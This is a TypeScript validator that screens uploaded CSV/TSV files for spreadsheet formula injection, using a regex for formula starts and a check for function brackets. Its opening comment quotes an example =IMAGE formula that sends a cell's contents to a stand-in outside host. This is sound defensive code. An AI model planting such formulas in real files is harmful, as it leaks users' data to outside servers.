// Whether text made a Google Sheet can run a function. A formula may take an address, such as
// =IMAGE("https://example.com/?x="&A1), and Sheets asks it as soon as the sheet exists.

const TABLE = /^text\/(?:csv|tab-separated-values)(?:; ?charset="?utf-8"?)?$/iu;
/**
 * Where a formula may begin: any =, or a sign or @ at what may be the start of a cell. A number with
 * its sign is none, unless what comes after it may go on with it: a line break or a tab ends a cell
 * only outside quotes, and where quotes begin is read differently by different programs. Each run of
 * spaces and unseen characters is looked at once, never again from its middle, so a long file takes no longer per line.
 */
const FORMULA =
  /[=]|(?:^|[,;|:^\t\r\n"'])(?:(?![\t\r\n])[\p{C}\p{Z}])*(?:@|[+\-\u2212](?![^\S\t\r\n]*\d(?:[\d.,%]|[^\S\t\r\n])*(?:$|[;|\t\r\n"'](?![\s%"']*[*/^&<>=({:]))))/u;

/**
 * Whether a file of this type and these bytes is a table without a function in it: UTF-8 text in
 * which no bracket follows what may begin a formula, since a function is only called with one. An
 * Office file is not looked into, so it is none.
 */
export const isPlainTable = (contentType: string, base64: string): boolean => {
  if (!TABLE.test(contentType)) {
    return false;
  }
  let text = "";
  try {
    text = new TextDecoder("utf-8", { fatal: true }).decode(
      Buffer.from(base64, "base64")
    );
  } catch {
    return false;
  }
  // Another width of a sign or a bracket may be read as the plain one.
  const plain = text.normalize("NFKC");
  const formula = plain.search(FORMULA);
  return (
    !plain.includes("\u0000") &&
    (formula === -1 || !plain.slice(formula).includes("("))
  );
};
